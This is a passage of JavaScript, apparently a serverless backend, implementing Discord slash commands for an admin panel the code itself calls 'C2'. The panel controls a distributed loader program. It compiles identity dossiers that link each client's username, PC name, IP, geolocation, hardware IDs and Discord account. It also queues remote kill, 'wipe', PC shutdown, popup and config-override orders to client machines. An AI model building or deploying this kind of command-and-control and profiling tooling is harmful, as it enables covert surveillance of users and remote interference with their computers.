        `**Bans:** HWID \`${c2State.revoked_hwids.length}\` | Anchor \`${c2State.revoked_anchors.length}\` | HW FP \`${c2State.revoked_fps.length}\` | Discord \`${c2State.revoked_dc.length}\` | Keys \`${c2State.revoked_keys.length}\` | Kill \`${c2State.kill_hwids.length}\`\n` +
        `**KV Issued Keys:** \`${(c2State.issued_keys || []).length}\` | **Lockdown:** \`${c2State.lockdown ? "ENABLED" : "OFF"}\`\n` +
        `**MOTD:** \`${c2State.motd || "(none)"}\``
    );
  }

  if (name === "keys") {
    const issued = (c2State.issued_keys || []).slice(-12).reverse();
    const issuedTxt = issued.length
      ? issued.map((k) => `• \`${k.key_tag}\` (${k.plan} / ${k.label}${k.hwid_locked ? " / HWID-locked" : ""})`).join("\n")
      : "`none recorded in KV`";
    const revTxt = c2State.revoked_keys.length ? c2State.revoked_keys.map((k) => `\`${k}\``).join(", ") : "`none`";
    return discordEmbedResp("KV Vault Keys Overview", 5793266, `**Recent Minted Keys (${(c2State.issued_keys || []).length} total):**\n${issuedTxt}\n\n**Claimed:** \`${Object.keys(c2State.key_claims || {}).length}\` | **Revoked Keys:** ${revTxt}`, true);
  }

  if (name === "whois") {
    const q = getOpt(opts, "query");
    const c = cleanDiscordToken(q).toLowerCase();
    const matches = sessions.filter((s) =>
      [s.hwid, s.prev_hwid, s.hwid_history, s.anchor, s.hw_fp, s.disk_id, s.dc_id, s.dc_user, s.ip, s.user, s.pc, s.key_tag]
        .some((v) => String(v || "").toLowerCase().includes(c))
    );
    if (!matches.length) return discordEmbedResp("Whois Lookup", 5793266, `No matching records for \`${q}\`.`);
    const desc = matches
      .slice(-5)
      .reverse()
      .map(
        (s) =>
          `**${s.user || "?"}@${s.pc || "?"}** [${s.revoked ? "REVOKED" : s.kill_ordered ? "KILL" : "OK"}]\n` +
          `• **Discord:** ${formatDiscordLabel(s.dc_id, s.dc_user)} ${s.dc_id ? `(\`${s.dc_id}\`)` : ""}\n` +
          (s.dc_history ? `• **Discord History:** ${s.dc_history}\n` : "") +
          `• **IP / Geo:** \`${s.ip || "-"}\` ${s.geo ? `(${s.geo})` : ""}${s.asn ? ` | \`AS${s.asn}\`` : ""}${s.vpn_flag ? " **[VPN/DC]**" : ""} | **Key:** \`${s.key_tag || "-"}\` (\`${s.label || "-"}\`)\n` +
          `• **HWID:** \`${s.hwid || "-"}\`\n` +
          (s.prev_hwid ? `• **Prev HWID:** \`${s.prev_hwid}\`\n` : "") +
          (s.hwid_history ? `• **HWID History:** \`${s.hwid_history}\`\n` : "") +
          `• **Anchor / FP:** \`${(s.anchor || "-").slice(0, 18)}\` / \`${(s.hw_fp || "-").slice(0, 18)}\`\n` +
          `• **Spoofs:** \`${s.spoof_count || 0}\` ${s.spoof_reason ? `(\`${s.spoof_reason}\`)` : ""}` +
          (s.last_tamper ? `\n• **Last Tamper:** \`${s.last_tamper}\`` : "") +
          (c2State.notes?.[s.dc_id || s.hwid || s.key_tag] ? `\n• **Note:** \`${c2State.notes[s.dc_id || s.hwid || s.key_tag]}\`` : "")
      )
      .join("\n\n");
    return discordEmbedResp("Identity Dossier (/whois)", 5793266, desc, true);
  }

  if (name === "checkmember") {
    const targetDc = cleanDiscordToken(getOpt(opts, "user"));
    if (!targetDc || !/^[0-9]{15,22}$/.test(targetDc)) {
      return discordEmbedResp("Check Member Error", 15158332, "Provide a valid Discord user ID or @mention.", true);
    }
    const guildId = env.DISCORD_GUILD_ID || c2State.guild_id;
    const mem = await fetchGuildMember(env, guildId, targetDc);
    const linkedKeys = Object.entries(c2State.key_claims || {})
      .filter(([, v]) => v && v.dc_id === targetDc)
      .map(([k]) => `\`${k}\``);
    const linkedSess = sessions.filter((s) => s.dc_id === targetDc);
    const createdUnix = discordSnowflakeCreatedUnix(targetDc);
    const ageDays = createdUnix ? Math.max(0, Math.floor((now - createdUnix) / 86400)) : 0;
    const statusTxt = !env.DISCORD_BOT_TOKEN
      ? "Bot token not configured"
      : !guildId
        ? "Unknown Guild ID"
        : mem.inGuild === true
          ? `**IN SERVER** (roles: ${mem.roles.length}, joined ${(mem.joinedAt || "").slice(0, 10) || "-"})`
          : mem.inGuild === false
            ? "**NOT IN SERVER** (left or kicked)"
            : "Lookup failed";
    return discordEmbedResp(
      "Discord Member Inspection",
      mem.inGuild === false ? 15105570 : 5763719,
      `**User:** <@${targetDc}> (\`${targetDc}\`)\n` +
        `**Account Age:** \`${ageDays} days\`\n` +
        `**Server Status:** ${statusTxt}\n` +
        `**Claimed Keys:** ${linkedKeys.length ? linkedKeys.join(", ") : "None"}\n` +
        `**Linked Sessions:** \`${linkedSess.length}\` | **Banned:** \`${c2State.revoked_dc.includes(targetDc) ? "YES" : "NO"}\``,
      true
    );
  }

  if (name === "security") {
    const setting = getOpt(opts, "setting");
    const mode = getOpt(opts, "mode").toLowerCase();
    const sec = c2State.security || {};
    if (setting && (mode === "on" || mode === "off")) {
      const val = mode === "on";
      if (Object.prototype.hasOwnProperty.call(sec, setting)) {
        sec[setting] = val;
        c2State.security = sec;
        await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin security ${setting}=${val ? "ON" : "OFF"}`)]);
      }
    }
    return discordEmbedResp(
      "C2 & Bot Security Policy",
      5793266,
      `• \`require_claim\` (Must \`/claim\` in Discord): **${sec.require_claim ? "ON" : "OFF"}**\n` +
        `• \`require_guild\` (Must remain in server): **${sec.require_guild ? "ON" : "OFF"}**\n` +
        `• \`block_vpn\` (Reject Hosting/VPN ASNs): **${sec.block_vpn ? "ON" : "OFF"}**\n` +
        `• \`auto_freeze\` (Auto-freeze shared keys): **${sec.auto_freeze !== false ? "ON" : "OFF"}**\n` +
        `• \`strict_hmac\` (Verify signed telemetry): **${sec.strict_hmac !== false ? "ON" : "OFF"}**\n` +
        `• **Claimed Keys:** \`${Object.keys(c2State.key_claims || {}).length}\` | **Guild ID:** \`${env.DISCORD_GUILD_ID || c2State.guild_id || "auto"}\``,
      true
    );
  }

  if (name === "discord") {
    const q = getOpt(opts, "query");
    const c = cleanDiscordToken(q).toLowerCase();
    const matches = sessions.filter((s) =>
      [s.hwid, s.prev_hwid, s.anchor, s.hw_fp, s.dc_id, s.dc_user, s.ip, s.user, s.pc, s.key_tag]
        .some((v) => String(v || "").toLowerCase().includes(c))
    );
    if (!matches.length) return discordEmbedResp("Discord Attribution", 5793266, `No matching records for \`${q}\`.`);
    const desc = matches
      .slice(-8)
      .reverse()
      .map((s) => `• **${s.user || "?"}@${s.pc || "?"}** -> ${formatDiscordLabel(s.dc_id, s.dc_user)} | HWID \`${(s.hwid || "-").slice(0, 16)}\` | Key \`${s.key_tag || "-"}\``)
      .join("\n");
    return discordEmbedResp("Discord User Attribution (/discord)", 5793266, desc, true);
  }

  if (name === "vms") {
    const list = sessions.filter(
      (s) =>
        String(s.last_tamper || "").toLowerCase().includes("virtual machine") ||
        String(s.status || "").toLowerCase().includes("tamper") ||
        (s.guard_tier || 0) > 0
    );
    if (!list.length) return discordEmbedResp("VM & Tamper Log", 5763719, "No Virtual Machine or tamper attempts recorded yet.", true);
    const desc = list
      .slice(-12)
      .reverse()
      .map(
        (s) =>
          `• **${s.user || "?"}@${s.pc || "?"}** | DC ${formatDiscordLabel(s.dc_id, s.dc_user)} | IP \`${s.ip || "-"}\`${s.geo ? ` (${s.geo})` : ""}\n` +
          `  Reason: \`${s.last_tamper || s.status || "Tamper"}\` | HWID \`${(s.hwid || "-").slice(0, 16)}\``
      )
      .join("\n");
    return discordEmbedResp("Blocked VM & Tamper Attempts (/vms)", 15158332, desc, true);
  }

  if (name === "vpn") {
    const list = sessions.filter((s) => s.vpn_flag);
    if (!list.length) return discordEmbedResp("VPN / Hosting ASN Report", 5763719, "No sessions currently flagged on VPN / Hosting ASNs.", true);
    const desc = list
      .slice(-12)
      .reverse()
      .map(
        (s) =>
          `• **${s.user || "?"}@${s.pc || "?"}** | DC ${formatDiscordLabel(s.dc_id, s.dc_user)} | IP \`${s.ip || "-"}\`\n` +
          `  Network: \`AS${s.asn || "?"} ${s.isp || s.geo || "-"}\` | Key \`${s.key_tag || "-"}\``
      )
      .join("\n");
    return discordEmbedResp("VPN / Datacenter Flagged Sessions (/vpn)", 15105570, desc, true);
  }

  if (name === "ip") {
    const q = getOpt(opts, "query").trim().toLowerCase();
    const matches = sessions.filter((s) => String(s.ip || "").toLowerCase().includes(q));
    if (!matches.length) return discordEmbedResp("IP Reverse Lookup", 5793266, `No sessions matched IP \`${q}\`.`, true);
    const desc = matches
      .slice(-10)
      .reverse()
      .map(
        (s) =>
          `• \`${s.ip}\`${s.asn ? ` (\`AS${s.asn}\`)` : ""} -> **${s.user || "?"}@${s.pc || "?"}** | DC ${formatDiscordLabel(s.dc_id, s.dc_user)}\n` +
          `  HWID \`${(s.hwid || "-").slice(0, 16)}\` | Key \`${s.key_tag || "-"}\` | [${s.revoked ? "REVOKED" : "OK"}]`
      )
      .join("\n");
    return discordEmbedResp(`IP Lookup: ${q}`, 5793266, desc, true);
  }

  if (name === "findkey") {
    const q = getOpt(opts, "key_tag").trim().toUpperCase();
    const claim = c2State.key_claims?.[q];
    const usage = c2State.key_usage?.[q];
    const linked = sessions.filter((s) => String(s.key_tag || "").toUpperCase().includes(q) || String(s.label || "").toUpperCase().includes(q));
    const isRev = c2State.revoked_keys.some((k) => k.toUpperCase() === q);
    const isTrusted = c2State.trusted_keys.some((k) => k.toUpperCase() === q);
    const lines = [
      `**Status:** ${isRev ? "**REVOKED**" : isTrusted ? "**TRUSTED**" : "**ACTIVE**"}`,
      `**Claimed Discord:** ${claim ? `<@${claim.dc_id}> (\`${claim.dc_user}\`, age \`${claim.acct_age_days || 0}d\`)` : "Unclaimed"}`,
      `**Distinct FPs / IPs:** \`${usage?.fps?.length || 0}\` FPs / \`${usage?.ips?.length || 0}\` IPs | **Share Strikes:** \`${usage?.share_strikes || 0}\``,
      `**Sessions Found:** \`${linked.length}\``,
    ];
    for (const s of linked.slice(-5).reverse()) {
      lines.push(`• \`${s.key_tag || "-"}\` (\`${s.label || "-"}\`) -> **${s.user || "?"}@${s.pc || "?"}** | DC ${formatDiscordLabel(s.dc_id, s.dc_user)} | IP \`${s.ip || "-"}\``);
    }
    return discordEmbedResp(`Key Inspector: ${q}`, isRev ? 15158332 : 5793266, lines.join("\n"), true);
  }

  if (name === "note") {
    const rawTarget = getOpt(opts, "target").trim();
    const keyId = cleanDiscordToken(rawTarget);
    const noteTxt = getOpt(opts, "text").trim();
    if (!noteTxt) {
      const existing = c2State.notes?.[keyId] || "";
      return discordEmbedResp(`Admin Note: ${rawTarget}`, 5793266, existing ? `\`${existing}\`` : "No note saved for this target.", true);
    }
    if (noteTxt.toLowerCase() === "clear" || noteTxt.toLowerCase() === "none") {
      delete c2State.notes[keyId];
      await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin clear note ${keyId}`)]);
      return discordEmbedResp("Note Cleared", 16753920, `Cleared note for \`${rawTarget}\`.`, true);
    }
    c2State.notes[keyId] = noteTxt.slice(0, 200);
    await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin set note ${keyId}`)]);
    return discordEmbedResp("Note Saved", 5763719, `Saved note for \`${rawTarget}\`:\n\`${c2State.notes[keyId]}\``, true);
  }

  if (name === "resethwid") {
    const raw = getOpt(opts, "key_tag").trim().toUpperCase();
    c2State.revoked_keys = c2State.revoked_keys.filter((k) => !k.toUpperCase().includes(raw));
    if (c2State.key_usage) {
      for (const k of Object.keys(c2State.key_usage)) {
        if (k.toUpperCase().includes(raw)) {
          c2State.key_usage[k].fps = [];
          c2State.key_usage[k].anchors = [];
          c2State.key_usage[k].share_strikes = 0;
        }
      }
    }
    let cleared = 0;
    for (const s of sessions) {
      if ((s.key_tag && s.key_tag.toUpperCase().includes(raw)) || (s.label && s.label.toUpperCase().includes(raw))) {
        if (s.hwid) unbanHwidLinked(c2State, sessions, s.hwid);
        s.spoof_count = 0;
        s.prev_hwid = "";
        s.spoof_reason = "";
        s.revoked = false;
        cleared++;
      }
    }
    await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin resethwid ${raw} (${cleared})`)]);
    return discordEmbedResp("HWID & Key Locks Reset", 5763719, `Cleared key-share locks, spoof counters & HWID revokes for \`${raw}\` across \`${cleared}\` session(s).`, true);
  }

  if (name === "spoofs") {
    const list = sessions.filter((s) => (s.spoof_count || 0) > 0 || s.prev_hwid);
    if (!list.length) return discordEmbedResp("HWID Spoof Log", 5763719, "No HWID spoof attempts detected yet.");
    const desc = list
      .slice(-12)
      .reverse()
      .map(
        (s) =>
          `• **${s.user || "?"}@${s.pc || "?"}** | DC ${formatDiscordLabel(s.dc_id, s.dc_user)} | IP \`${s.ip || "-"}\`\n` +
          `  Prev \`${(s.prev_hwid || "-").slice(0, 16)}\` -> New \`${(s.hwid || "-").slice(0, 16)}\` (${s.spoof_reason || "Mismatch"})`
      )
      .join("\n");
    return discordEmbedResp("Detected HWID Spoofers", 15158332, desc);
  }

  if (name === "version") {
    const manRes = await handleVersionProxy(env);
    const man = await manRes.json().catch(() => ({}));
    const exe = (man.files || []).find((f) => f.name === "InternalHost.exe");
    const vers = [...new Set(sessions.map((s) => s.loader_ver).filter(Boolean))];
    return discordEmbedResp(
      "Loader Versions & Release Info",
      5793266,
      `**Published EXE SHA256:** \`${exe ? exe.sha256.slice(0, 16) : "N/A"}\`\n` +
        `**Signed Manifest Sig:** \`${man.sig ? man.sig.slice(0, 24) + "..." : "N/A"}\`\n` +
        `**Connected Client Versions:** ${vers.length ? vers.map((v) => `\`${v}\``).join(", ") : "none yet"}`
    );
  }

  if (name === "log") {
    const count = Math.min(50, Math.max(1, parseInt(getOpt(opts, "count") || "15", 10) || 15));
    const logs = ((await env.SLTN_KV.get("state:logs", "json")) || []).slice(-count);
    const txt = logs.length ? logs.map((l) => `\`${new Date(l.ts * 1000).toISOString().slice(11, 19)}\` ${l.text}`).join("\n") : "No logs yet.";
    return discordEmbedResp(`Activity Log (last ${logs.length})`, 5793266, txt, true);
  }

  if (name === "revoked") {
    const fmt = (arr, sl) => (arr.length ? arr.map((x) => `\`${sl ? x.slice(0, sl) + "..." : x}\``).join(", ") : "None");
    return discordEmbedResp(
      "Revoked Identifiers",
      16753920,
      `**Banned HWIDs:** ${fmt(c2State.revoked_hwids, 20)}\n` +
        `**Banned Anchors:** ${fmt(c2State.revoked_anchors, 20)}\n` +
        `**Banned HW FPs:** ${fmt(c2State.revoked_fps, 20)}\n` +
        `**Banned Discord IDs:** ${c2State.revoked_dc.length ? c2State.revoked_dc.map((d) => `<@${d}>`).join(", ") : "None"}\n` +
        `**Banned IPs:** ${fmt(c2State.revoked_ips || [], 0)}\n` +
        `**Revoked Keys:** ${fmt(c2State.revoked_keys, 0)}\n` +
        `**Kill List:** ${fmt(c2State.kill_hwids, 20)}\n` +
        `**Shutdown Queue:** ${fmt(c2State.shutdown_hwids || [], 20)}`,
      true
    );
  }

  if (name === "trust") {
    const raw = getOpt(opts, "target").trim();
    if (!raw) {
      const fmt = (arr, sl) => (arr && arr.length ? arr.map((x) => `\`${sl ? x.slice(0, sl) + "..." : x}\``).join(", ") : "None");
      return discordEmbedResp(
        "Trusted Whitelist",
        5763719,
        `**Discord:** ${c2State.trusted_dc.length ? c2State.trusted_dc.map((d) => (/^\d{15,22}$/.test(d) ? `<@${d}>` : `\`${d}\``)).join(", ") : "None"}\n` +
          `**HWIDs:** ${fmt(c2State.trusted_hwids, 18)}\n` +
          `**Anchors:** ${fmt(c2State.trusted_anchors, 16)}\n` +
          `**Hardware FPs:** ${fmt(c2State.trusted_fps, 16)}\n` +
          `**Keys:** ${fmt(c2State.trusted_keys, 0)}\n` +
          `**IPs:** ${fmt(c2State.trusted_ips, 0)}`,
        true
      );
    }
    const { added, matchedSession } = trustTargetAndLinked(c2State, sessions, raw);
    await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin trust ${raw}`)]);
    return discordEmbedResp(
      "User Trusted (No-Flag Whitelist)",
      5763719,
      `Whitelisted \`${raw}\`${matchedSession ? " and all linked session identifiers" : ""}.\n` +
        `They will never be auto-flagged, spoof-banned, or killed.\n` +
        `**Added:** ${added.length ? added.map((x) => `\`${x.slice(0, 22)}\``).join(", ") : "Already trusted (cleared any active flags)"}`,
      true
    );
  }

  if (name === "untrust") {
    const raw = getOpt(opts, "target").trim();
    if (!raw) return discordEmbedResp("Untrust Error", 15158332, "Provide a Discord ID/@user, HWID, Key, or IP.", true);
    const removed = untrustTarget(c2State, raw);
    await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin untrust ${raw}`)]);
    return discordEmbedResp("Removed From Trusted Whitelist", 16753920, `Removed \`${removed}\` whitelist entries matching \`${raw}\`.`, true);
  }

  if (name === "banip") {
    const ip = getOpt(opts, "ip").trim();
    if (!ip) return discordEmbedResp("Ban IP Error", 15158332, "Provide an IP address.", true);
    uniqPush(c2State.revoked_ips, ip);
    let hits = 0;
    for (const s of sessions) {
      if (s.ip === ip) {
        s.revoked = true;
        if (s.hwid) uniqPush(c2State.revoked_hwids, s.hwid);
        hits++;
      }
    }
    await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin banip ${ip} (${hits})`)]);
    return discordEmbedResp("IP Banned", 15158332, `Banned IP \`${ip}\` (\`${hits}\` linked sessions revoked).`, true);
  }

  if (name === "unbanip") {
    const ip = getOpt(opts, "ip").trim();
    if (!ip) return discordEmbedResp("Unban IP Error", 15158332, "Provide an IP address.", true);
    c2State.revoked_ips = (c2State.revoked_ips || []).filter((x) => x !== ip);
    for (const s of sessions) if (s.ip === ip && s.hwid) unbanHwidLinked(c2State, sessions, s.hwid);
    await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin unbanip ${ip}`)]);
    return discordEmbedResp("IP Unbanned", 5763719, `Unbanned IP \`${ip}\`.`, true);
  }

  if (name === "ban") {
    const raw = getOpt(opts, "hwid");
    const target = resolveHwidTarget(raw, c2State, sessions);
    if (!target) return discordEmbedResp("Ban Error", 15158332, "Missing target.");
    const { ancOut } = banHwidAndLinked(c2State, sessions, target);
    await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin ban ${target}`)]);
    return discordEmbedResp("HWID + Anchor Revoked", 15158332, `Banned HWID \`${target}\`${ancOut ? `\nLocked Anchor \`${ancOut.slice(0, 16)}...\`` : "."}`);
  }

  if (name === "unban") {
    const raw = getOpt(opts, "hwid");
    const target = resolveHwidTarget(raw, c2State, sessions);
    if (!target) return discordEmbedResp("Unban Error", 15158332, "Missing target.");
    const linked = unbanHwidLinked(c2State, sessions, target);
    await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin unban ${target}`)]);
    return discordEmbedResp("HWID + Anchor Unbanned", 5763719, `Unbanned \`${target}\`\nCleared linked keys: ${linked.length ? linked.map((k) => `\`${k}\``).join(", ") : "none"}`);
  }

  if (name === "banfp") {
    const q = getOpt(opts, "hwid").trim().toLowerCase();
    let fp = q;
    for (const s of sessions) {
      if (s.hw_fp && ((s.hwid && s.hwid.toLowerCase().startsWith(q)) || s.hw_fp.toLowerCase().startsWith(q) || (s.anchor && s.anchor.toLowerCase().startsWith(q)))) {
        fp = s.hw_fp;
        break;
      }
    }
    uniqPush(c2State.revoked_fps, fp);
    let hit = 0;
    for (const s of sessions) {
      if (s.hw_fp === fp || (s.hwid && s.hwid.toLowerCase().startsWith(q))) {
        s.revoked = true;
        uniqPush(c2State.revoked_hwids, s.hwid);
        uniqPush(c2State.revoked_anchors, s.anchor);
        uniqPush(c2State.revoked_dc, s.dc_id);
        hit++;
      }
    }
    await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin banfp ${fp}`)]);
    return discordEmbedResp("Hardware FP Banned", 15158332, `Banned Hardware FP \`${fp.slice(0, 24)}...\` (${hit} linked sessions).`);
  }

  if (name === "unbanfp") {
    const q = getOpt(opts, "hwid").trim().toLowerCase();
    let fp = q;
    for (const s of sessions) {
      if (s.hw_fp && ((s.hwid && s.hwid.toLowerCase().startsWith(q)) || s.hw_fp.toLowerCase().startsWith(q) || (s.anchor && s.anchor.toLowerCase().startsWith(q)))) {
        fp = s.hw_fp;
        break;
      }
    }
    c2State.revoked_fps = c2State.revoked_fps.filter((f) => f.toLowerCase() !== fp.toLowerCase());
    for (const s of sessions) {
      if (s.hw_fp === fp) unbanHwidLinked(c2State, sessions, s.hwid || fp);
    }
    await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin unbanfp ${fp}`)]);
    return discordEmbedResp("Hardware FP Unbanned", 5763719, `Restored Hardware FP \`${fp.slice(0, 24)}...\`.`);
  }

  if (name === "bandc") {
    const dc = cleanDiscordToken(getOpt(opts, "user"));
    let targetId = dc;
    for (const s of sessions) {
      if (s.dc_id && (s.dc_id === dc || (s.dc_user && s.dc_user.toLowerCase() === dc.toLowerCase()))) {
        targetId = s.dc_id;
        break;
      }
    }
    uniqPush(c2State.revoked_dc, targetId);
    let hit = 0;
    for (const s of sessions) {
      if (s.dc_id === targetId || (s.dc_user && s.dc_user.toLowerCase() === dc.toLowerCase())) {
        s.revoked = true;
        uniqPush(c2State.revoked_hwids, s.hwid);
        uniqPush(c2State.revoked_anchors, s.anchor);
        uniqPush(c2State.revoked_fps, s.hw_fp);
        hit++;
      }
    }
    await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin bandc ${targetId}`)]);
    return discordEmbedResp("Discord Account Banned", 15158332, `Banned Discord <@${targetId}> (\`${targetId}\`). Linked sessions banned: \`${hit}\`.`);
  }

  if (name === "unbandc") {
    const dc = cleanDiscordToken(getOpt(opts, "user"));
    let targetId = dc;
    for (const s of sessions) {
      if (s.dc_id && (s.dc_id === dc || (s.dc_user && s.dc_user.toLowerCase() === dc.toLowerCase()))) {
        targetId = s.dc_id;
        break;
      }
    }
    c2State.revoked_dc = c2State.revoked_dc.filter((d) => d !== targetId);
    for (const s of sessions) {
      if (s.dc_id === targetId || (s.dc_user && s.dc_user.toLowerCase() === dc.toLowerCase())) {
        unbanHwidLinked(c2State, sessions, s.hwid || targetId);
      }
    }
    await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin unbandc ${targetId}`)]);
    return discordEmbedResp("Discord Account Unbanned", 5763719, `Restored Discord <@${targetId}> (\`${targetId}\`).`);
  }

  if (name === "wipe") {
    const target = resolveHwidTarget(getOpt(opts, "hwid"), c2State, sessions);
    if (!target) return discordEmbedResp("Wipe Error", 15158332, "Missing target.");
    banHwidAndLinked(c2State, sessions, target);
    uniqPush(c2State.kill_hwids, target);
    for (const s of sessions) if (s.hwid === target) s.kill_ordered = true;
    await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin wipe ${target}`)]);
    return discordEmbedResp("Remote Wipe + Ban Queued", 15158332, `Banned HWID/Anchor/FP/Discord & queued instant KILL for \`${target}\`.`);
  }

  if (name === "lockdown") {
    const mode = getOpt(opts, "mode").toLowerCase();
    if (mode === "on" || mode === "true" || mode === "1") c2State.lockdown = true;
    else if (mode === "off" || mode === "false" || mode === "0") c2State.lockdown = false;
    await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin lockdown=${c2State.lockdown}`)]);
    return discordEmbedResp("Global Lockdown Mode", c2State.lockdown ? 15158332 : 5763719, `Global loader lockdown is now **${c2State.lockdown ? "ENABLED (all check-ins blocked)" : "DISABLED (normal access)"}**.`);
  }

  if (name === "revkey") {
    const tag = getOpt(opts, "key_tag").trim().toUpperCase();
    if (!tag) return discordEmbedResp("Error", 15158332, "Missing key_tag.");
    uniqPush(c2State.revoked_keys, tag);
    for (const s of sessions) if (s.key_tag && s.key_tag.toUpperCase() === tag) s.revoked = true;
    await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin revoke-key ${tag}`)]);
    return discordEmbedResp("Key Tag Revoked", 15158332, `Revoked key: \`${tag}\``);
  }

  if (name === "unrevkey") {
    const tag = getOpt(opts, "key_tag").trim().toUpperCase();
    if (!tag) return discordEmbedResp("Error", 15158332, "Missing key_tag.");
    c2State.revoked_keys = c2State.revoked_keys.filter((k) => k.toUpperCase() !== tag);
    for (const s of sessions) if (s.key_tag && s.key_tag.toUpperCase() === tag) s.revoked = false;
    await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin unrevoke-key ${tag}`)]);
    return discordEmbedResp("Key Tag Unrevoked", 5763719, `Restored key: \`${tag}\``);
  }

  if (name === "kill") {
    const target = resolveHwidTarget(getOpt(opts, "hwid"), c2State, sessions);
    if (!target) return discordEmbedResp("Error", 15158332, "Missing target.");
    uniqPush(c2State.kill_hwids, target);
    for (const s of sessions) if (s.hwid === target) s.kill_ordered = true;
    await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin kill ${target}`)]);
    return discordEmbedResp("Remote Kill Queued", 15158332, `Kill order queued for HWID \`${target}\`. Terminates on next heartbeat.`);
  }

  if (name === "shutdown") {
    const target = resolveHwidTarget(getOpt(opts, "hwid"), c2State, sessions);
    if (!target) return discordEmbedResp("Error", 15158332, "Missing target.");
    if (!c2State.shutdown_hwids) c2State.shutdown_hwids = [];
    uniqPush(c2State.shutdown_hwids, target);
    await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin shutdown ${target}`)]);
    return discordEmbedResp("Remote Shutdown Queued", 15158332, `Shutdown order queued for HWID \`${target}\`. Target PC will shut down on next heartbeat.`);
  }

  if (name === "kick") {
    const raw = getOpt(opts, "target");
    const kept = sessions.filter((s) => !matchSessionToken(s, raw));
    const removed = sessions.length - kept.length;
    await Promise.all([saveSessions(env.SLTN_KV, kept), appendLog(env.SLTN_KV, `admin kick ${raw} (${removed})`)]);
    return discordEmbedResp("Session Removed", removed ? 5763719 : 16753920, `Removed \`${removed}\` session(s) matching \`${raw}\`.`);
  }

  if (name === "purge") {
    const kept = sessions.filter((s) => now - (s.last_seen || 0) <= 300);
    const removed = sessions.length - kept.length;
    await Promise.all([saveSessions(env.SLTN_KV, kept), appendLog(env.SLTN_KV, `admin purge offline (${removed})`)]);
    return discordEmbedResp("Offline Sessions Purged", 5763719, `Removed \`${removed}\` offline session(s) (>5m).`);
  }

  if (name === "motd") {
    const txt = getOpt(opts, "text").trim();
    if (!txt) {
      return discordEmbedResp("Current MOTD", 5793266, `Current banner: \`${c2State.motd || "(none)"}\``);
    }
    c2State.motd = txt.toLowerCase() === "clear" || txt.toLowerCase() === "none" ? "" : txt.slice(0, 200);
    await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin set motd: ${c2State.motd || "(cleared)"}`)]);
    return discordEmbedResp("MOTD Updated", 5763719, c2State.motd ? `Banner notice: \`${c2State.motd}\`` : "Loader MOTD cleared.");
  }

  if (name === "msg") {
    const target = resolveHwidTarget(getOpt(opts, "hwid"), c2State, sessions);
    if (!target) return discordEmbedResp("Error", 15158332, "Missing target.");
    const text = getOpt(opts, "text").trim();
    if (!text) return discordEmbedResp("Error", 15158332, "Missing message text.");
    if (!c2State.msg_queue) c2State.msg_queue = {};
    c2State.msg_queue[target] = text.slice(0, 500);
    await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin msg ${target}: ${text.slice(0, 80)}`), appendTimeline(env.SLTN_KV, target, { type: "msg", text: text.slice(0, 200) })]);
    return discordEmbedResp("Message Queued", 5763719, `Popup message queued for HWID \`${target}\`.\n\n**Message:** ${text.slice(0, 200)}\n\nWill display on target screen on next heartbeat.`);
  }

  if (name === "rcfg") {
    const target = resolveHwidTarget(getOpt(opts, "hwid"), c2State, sessions);
    if (!target) return discordEmbedResp("Error", 15158332, "Missing target.");
    const cfgKey = getOpt(opts, "key").trim().toLowerCase();
    const cfgVal = getOpt(opts, "value").trim();
    if (!cfgKey) return discordEmbedResp("Error", 15158332, "Missing config key.");
    if (!c2State.cfg_overrides) c2State.cfg_overrides = {};
    if (!c2State.cfg_overrides[target]) c2State.cfg_overrides[target] = {};
    if (cfgVal.toLowerCase() === "clear" || cfgVal.toLowerCase() === "reset") {
      delete c2State.cfg_overrides[target][cfgKey];
      if (Object.keys(c2State.cfg_overrides[target]).length === 0) delete c2State.cfg_overrides[target];
    } else {
      c2State.cfg_overrides[target][cfgKey] = cfgVal;
    }
    await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin rcfg ${target} ${cfgKey}=${cfgVal}`), appendTimeline(env.SLTN_KV, target, { type: "rcfg", key: cfgKey, value: cfgVal })]);
    const current = c2State.cfg_overrides[target];
    const cfgDisplay = current ? Object.entries(current).map(([k, v]) => `\`${k}\` = \`${v}\``).join("\n") : "(none)";
